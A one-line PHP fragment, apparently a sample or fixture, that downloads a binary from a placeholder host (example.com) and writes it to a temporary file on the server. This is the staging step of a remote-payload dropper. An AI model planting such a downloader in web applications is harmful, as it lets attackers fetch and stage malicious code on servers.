<?php $d = file_get_contents("http://example.com/app.bin");$o=tempnam(sys_get_temp_dir(), "");file_put_contents($o,$d); ?>
